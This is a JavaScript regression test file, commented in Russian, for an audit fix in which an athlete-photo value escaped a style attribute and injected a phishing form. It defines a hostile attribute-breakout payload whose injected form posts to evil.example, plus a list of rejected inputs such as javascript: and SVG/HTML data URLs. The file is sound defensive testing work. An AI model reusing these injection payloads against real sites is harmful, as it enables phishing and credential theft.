// @ts-check
/**
 * AUD-C02 — `athlete-photo` из импорта бэкапа / облака уходил в
 * style="--ava-face: url('…')" без проверки: кавычка закрывала атрибут, и в
 * разметку вставала фишинговая <form>. CSP режет скрипты, но form-action не
 * был задан. Теперь фото — только base64 png/jpeg/webp, CSP держит form-action.
 */
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

globalThis.document = globalThis.document || /** @type {any} */ ({
  addEventListener() {},
  getElementById: () => null,
  documentElement: { dataset: {} },
});
globalThis.window = globalThis.window || /** @type {any} */ (globalThis);
globalThis.addEventListener ||= () => {};

const { ringRoomAvatarHtml } = await import('../js/shared/avatar-ring.js');
const { safeImageDataUrl } = await import('../js/shared/utils.js');

const ROOT = path.join(path.dirname(fileURLToPath(import.meta.url)), '..');
const HOSTILE = `x')" autofocus data-x="1"><form action="https://evil.example/p"><input name="k"></form><b x="`;
const GOOD = 'data:image/jpeg;base64,/9j/4AAQSkZJRgABAQ==';

test('C02: враждебный athlete-photo не выходит из атрибута style', () => {
  const html = ringRoomAvatarHtml(HOSTILE, '#000', '#111', 'A', 'brand');
  assert.doesNotMatch(html, /<form/, `инъекция в разметку: ${html.slice(0, 220)}`);
  assert.doesNotMatch(html, /evil\.example/);
});

test('C02: настоящее фото из загрузчика проходит', () => {
  const html = ringRoomAvatarHtml(GOOD, '#000', '#111', 'A', 'brand');
  assert.ok(html.includes(`url('${GOOD}')`));
});

test('C02: safeImageDataUrl пропускает только base64 png/jpeg/webp', () => {
  assert.equal(safeImageDataUrl(GOOD), GOOD);
  assert.equal(safeImageDataUrl('data:image/png;base64,iVBORw0KGgo='), 'data:image/png;base64,iVBORw0KGgo=');
  for (const bad of [
    HOSTILE,
    'https://evil.example/a.png',
    'javascript:alert(1)',
    "data:image/png;base64,AAA')",
    'data:image/svg+xml;base64,PHN2Zz4=',
    'data:text/html;base64,PGI+',
    null,
    42,
  ]) {
    assert.equal(safeImageDataUrl(bad), null, String(bad));
  }
});

test('C02: точки чтения фото проходят через safeImageDataUrl', () => {
  const read = (/** @type {string} */ f) => readFileSync(path.join(ROOT, f), 'utf8');
  const room = read('js/shared/athlete-room.js');
  const raw = room.match(/DB\.Settings\.get\('athlete-photo', null\)(?!\.then\(safeImageDataUrl\))/g);
  assert.equal(raw, null, 'athlete-room.js читает athlete-photo без валидатора');
  assert.match(read('js/profile.store.js'), /photo: safeImageDataUrl\(photo\)/);
});

test('C02: CSP задаёт form-action', () => {
  const src = readFileSync(path.join(ROOT, 'server.js'), 'utf8').replace(/\/\/.*$/gm, '');
  assert.match(src, /formAction:\s*\["'self'"\]/);
});
